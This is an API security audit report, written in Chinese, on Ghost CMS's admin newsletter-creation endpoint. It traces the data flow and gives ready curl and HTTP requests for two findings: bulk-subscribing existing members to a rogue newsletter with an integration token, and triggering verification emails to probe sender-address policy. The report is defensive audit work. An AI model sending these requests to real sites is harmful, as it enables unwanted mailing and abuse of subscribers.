# 接口审计报告

## 1. 审计入口
- 审计函数：`api.newsletters.add`
- 路由/URL：`POST /ghost/api/admin/newsletters`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):378
  - [newsletters.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/newsletters.js):56
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `newsletters[0].name` 等 | JSON body | mixed | 是 | newsletter 配置字段 |
| 查询参数 | `include` | Query string | string | 是 | 响应扩展 |
| 查询参数 | `opt_in_existing` | Query string | bool | 是 | 是否把现有成员批量加入 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 可用 |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):378 注册：`router.post('/newsletters', mw.authAdminApi, http(api.newsletters.add));`
2. `tokenPermissionCheck` 对 `newsletters POST` 放行 integration token。
3. endpoint 在 [newsletters.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/newsletters.js):56：
   - 允许 `include`、`opt_in_existing`
   - 调用 `newslettersService.add(frame.data.newsletters[0], frame.options)`
4. `NewslettersService.add()` 在 [newsletters-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/newsletters/newsletters-service.js):122：
   - 若 `opt_in_existing=true`，在事务中创建 newsletter 并给现有成员批量订阅
   - 对 active newsletter 先走 `limitService.errorIfWouldGoOverLimit('newsletters')`
   - 清理/校验需要邮件验证的 sender 属性
   - `NewsletterModel.add(cleanedAttrs, options)`
   - 若 `opt_in_existing`，调用 `MemberModel.fetchAllSubscribed()` 找成员，再 `newsletter.subscribeMembersById(memberIds, options)`
   - 对需要验证的邮箱属性发送 magic link 验证邮件

## 4. 漏洞列表

### 漏洞 1: integration token 可创建 newsletter 并批量把现有成员加入新邮件列表
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口不仅创建 newsletter，还支持 `opt_in_existing=true`，把现有已订阅成员批量加入新 newsletter。攻击者获得 integration token 后，可直接扩展邮件触达面或制造恶意列表。
- 漏洞触发数据流：
  `POST /ghost/api/admin/newsletters?opt_in_existing=true`
  -> `tokenPermissionCheck` 放行 `newsletters POST`
  -> `api.newsletters.add`
  -> `NewslettersService.add`
  -> `NewsletterModel.add`
  -> `MemberModel.fetchAllSubscribed`
  -> `newsletter.subscribeMembersById(memberIds)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/newsletters?opt_in_existing=true HTTP/1.1
Host: target
Authorization: Ghost INTEGRATION_TOKEN
Content-Type: application/json

{
  "newsletters": [{
    "name": "Rogue Newsletter",
    "status": "active"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Authorization: Ghost INTEGRATION_TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/newsletters?opt_in_existing=true' \
  --data '{"newsletters":[{"name":"Rogue Newsletter","status":"active"}]}'
```
- 影响：
  可新增邮件资产并批量影响成员订阅关系，风险覆盖合规、骚扰和运营配置。
- 利用前提：
  需要有效 integration token。
- 现有防护：
  active newsletter 数量受 `limitService` 约束；sender 类地址需要验证。
- 绕过/失败原因分析：
  sender 校验不能缓解“谁可以建列表并批量拉人”的问题。

### 漏洞 2: sender 邮箱验证链可被用于触发验证邮件和邮件配置探测
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  创建时如果设置需要验证的 sender 属性，服务会移除该属性并发送 magic link 验证邮件。攻击者可借此探测允许的发件地址策略，或对可控邮箱触发验证消息。
- 漏洞触发数据流：
  sender attrs
  -> `prepAttrsForEmailVerification`
  -> `emailsToVerify[]`
  -> `respondWithEmailVerification`
  -> `sendEmailVerificationMagicLink`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/newsletters HTTP/1.1
Host: target
Authorization: Ghost TOKEN
Content-Type: application/json

{
  "newsletters": [{
    "name": "Probe",
    "sender_email": "test@example.com"
  }]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X POST \
  -H 'Authorization: Ghost TOKEN' \
  -H 'Content-Type: application/json' \
  'https://target/ghost/api/admin/newsletters' \
  --data '{"newsletters":[{"name":"Probe","sender_email":"test@example.com"}]}'
```
- 影响：
  可触发验证邮件、探测邮箱策略，并为后续邮件配置滥用做准备。
- 利用前提：
  需要 token。
- 现有防护：
  `emailAddressService` 会阻止不允许的地址。
- 绕过/失败原因分析：
  这更偏业务滥用面，但与 integration token 过宽结合后风险更大。

## 5. 待验证点
- integration token 是否能设置 `feedback_enabled`、`sender_reply_to` 等高影响字段。

## 6. 结论
这是邮件资产面的高危写接口。核心问题是 integration token 可以创建 newsletter，并可选择把现有成员批量加入。
